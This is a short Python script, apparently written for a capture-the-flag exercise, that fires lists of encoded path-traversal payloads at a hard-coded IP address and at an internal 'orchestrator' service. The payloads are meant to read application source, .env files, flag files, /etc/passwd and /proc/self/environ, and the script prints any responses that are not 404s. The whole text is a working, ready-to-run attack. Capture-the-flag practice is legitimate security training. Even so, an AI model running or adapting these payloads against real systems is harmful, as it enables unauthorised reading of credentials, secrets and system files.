import sys,time,json,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
B="http://20.207.193.56:8796"
def is404_orch(b):
    return '"status":404' in b
print("== orchestrator /assets traversal ==", flush=True)
segs=["../config","..%2fconfig","%2e%2e%2fconfig","%2e%2e/config","..%252fconfig","....//config","..;/config",".%2e/config","%2e./config",
"../../app.py","..%2f..%2fapp.py","%2e%2e%2f%2e%2e%2fapp.py","../app.py","..%2fapp.py","%2e%2e%2fapp.py","..%2fmain.py","..%2fconfig.py","..%2f.env","..%2fconfig.json","..%2fflag.txt","..%2fflag",
"../../../../etc/passwd","..%2f..%2f..%2f..%2fetc%2fpasswd","%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd","../../../../proc/self/environ","..%2f..%2f..%2f..%2fproc%2fself%2fenviron"]
for s in segs:
    u="http://orchestrator:9000/assets/"+s
    st,b=probe(u, OP)
    ok=is404_orch(b)
    if not ok:
        print("ORCH TRAV HIT",s,"outer",st,b[:250].replace("\n"," "),flush=True)
    time.sleep(0.5)
print("== edge /static traversal ==", flush=True)
def eget(p):
    req=urllib.request.Request(B+p)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(400)
    except urllib.error.HTTPError as e: return e.code, e.read(400)
    except Exception as e: return -1, str(e)[:80].encode()
esegs=["../app.js","..%2fapp.js","%2e%2e%2fapp.js","../config","..%2fconfig","%2e%2e%2fconfig","../../app.py","..%2f..%2fapp.py","%2e%2e%2f%2e%2e%2fapp.py","..%2f..%2f.env","....//app.js","..%2fstatic%2fapp.js"]
for s in esegs:
    st,body=eget("/static/"+s)
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("EDGE TRAV HIT",s,st,len(body),body[:200],flush=True)
    time.sleep(0.5)
print("DONE")
